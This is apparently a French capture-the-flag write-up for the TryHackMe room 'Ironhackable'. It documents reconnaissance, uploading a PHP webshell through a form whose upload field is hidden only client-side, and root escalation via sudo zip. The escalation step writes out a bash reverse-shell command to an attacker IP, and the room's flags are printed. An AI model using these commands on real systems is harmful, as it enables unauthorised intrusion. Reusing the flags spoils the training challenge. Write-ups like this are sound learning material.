---
title: "Ironhackable — De la reconnaissance web au root via un webshell et GTFOBins"
date: 2026-06-27
platform: TryHackMe
category: penetration-testing
difficulty: Medium
tools: [nmap, gobuster, curl, netcat, GTFOBins, CrackStation]
tactics: [Initial Access, Execution, Privilege Escalation]
summary: "Upload d'un webshell via un formulaire web vulnérable puis élévation de privilèges root via le binaire zip (GTFOBins)."
status: draft
---

## Contexte
Serveur web exposé (Apache) à auditer de bout en bout : reconnaissance des ports/services, exploitation d'un formulaire d'upload de fichier, puis élévation de privilèges jusqu'à root.

## Objectif
Reconstruire la chaîne complète : reconnaissance → upload d'un webshell → user flag → élévation de privilèges → root flag.

## Investigation

### Reconnaissance

Scan complet des ports :

    nmap -sS -Pn -T5 -p- 10.82.179.34

![nmap scan report showing 3 ports identified and 2 open](../../assets/Ironhackable/image-3.png)

3 ports exposés, 2 ouverts, 1 fermé (1337).

Identification du service web sur le port 80 :

    nmap -sV -p80 10.82.179.34

![nmap report with web server service identified](../../assets/Ironhackable/image-5.png)

Serveur web : Apache/2.4.41.

Brute-force des répertoires cachés avec gobuster :

    gobuster dir -u 10.82.179.34 -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt

![dirbuster report with 4 directories found](../../assets/Ironhackable/image-4.png)

4 répertoires découverts, dont un particulièrement intéressant : `uploads`.

### Exploitation

Objectif : obtenir un accès via l'upload d'un webshell PHP sur le serveur.

En explorant le site, `application.php` s'avère être un formulaire de contact avec un champ d'upload de fichier désactivé côté front (`<!--<input type="file" name="fileToUpload" ...>-->`), mais toujours actif côté serveur.

Upload du webshell (p0wny@shell) via ce formulaire :

    curl -X POST http://10.82.179.34/de/en/application.php \
    -F "firstName=Ada" \
    -F "lastName=Lovelace" \
    -F "email=test@test.com" \
    -F "phone=123456789" \
    -F "fileToUpload=@web_shell.php" \
    -F "submit=Submit" \
    -v

Accès au shell une fois le fichier déposé :

![screenshot of the p0wnyshell reverse shell](../../assets/Ironhackable/image-6.png)

En parcourant le système, découverte d'un dossier utilisateur `Ironhackable` contenant le user flag.

**User flag : `THM{K33P_PUSH1NG}`**

### Élévation de privilèges

Vérification des droits sudo de l'utilisateur courant :

    sudo -l

![result of sudo -l command showing the zip package](../../assets/Ironhackable/image-7.png)

Le binaire `zip` est utilisable en sudo sans mot de passe — recherche sur GTFOBins pour la technique d'abus :

![screenshot of GTFOBins website regarding the zip bin](../../assets/Ironhackable/image-8.png)

Mise en écoute côté attaquant (`nc -nlvp 4444`), puis abus du binaire zip pour obtenir un shell root :

    sudo zip /tmp/f /etc/hosts -T -TT 'bash -c "bash -i >& /dev/tcp/192.168.133.148/4444 0>&1" #'

![root shell accessed in the terminal](../../assets/Ironhackable/image-9.png)

Dans le dossier root, le flag est stocké sous forme de hash — cassé via CrackStation :

![crackstation screenshot of the hash decrypted](../../assets/Ironhackable/image-10.png)

**Root flag : `THM{ironhawk}`**

## Findings / IOCs

| Type | Valeur | Contexte |
|------|--------|----------|
| Service | Apache/2.4.41 | Serveur web exposé sur le port 80 |
| Répertoire caché | `/uploads` | Découvert via gobuster |
| Port fermé | 1337 | Identifié lors du scan nmap complet |
| Vecteur d'upload | `application.php` | Champ d'upload désactivé côté front, actif côté serveur |
| Webshell | p0wny@shell (PHP) | Uploadé via curl pour obtenir l'exécution de code |
| Binaire sudo abusable | `zip` | Élévation de privilèges via GTFOBins |
| User flag | `THM{K33P_PUSH1NG}` | Trouvé dans le home de l'utilisateur `Ironhackable` |
| Root flag | `THM{ironhawk}` | Hash trouvé dans `/root`, cassé via CrackStation |

## Outils & techniques
- **nmap** : scan complet des ports (`-p-`) puis identification de version de service (`-sV`).
- **gobuster** : brute-force de répertoires web avec SecLists.
- **curl** : exploitation manuelle d'un formulaire pour uploader un webshell malgré une restriction côté front uniquement.
- **GTFOBins** : identification de la technique d'abus du binaire `zip` en sudo.
- **netcat** : réception du reverse shell root.
- **CrackStation** : cassage du hash du root flag.

Technique clé retenue : une restriction d'upload désactivée uniquement côté client (HTML commenté) ne protège rien — toujours vérifier l'application côté serveur.

## Ce que j'en retiens
Une restriction de sécurité visible uniquement dans le HTML (et non appliquée côté serveur) est aussi utile qu'une porte fermée sans serrure. En SOC/pentest réel, ce genre de faiblesse rappelle l'importance de vérifier `sudo -l` systématiquement lors d'une post-exploitation : un binaire mal configuré en sudo (ici `zip`) suffit à transformer un accès applicatif limité en compromission root complète.
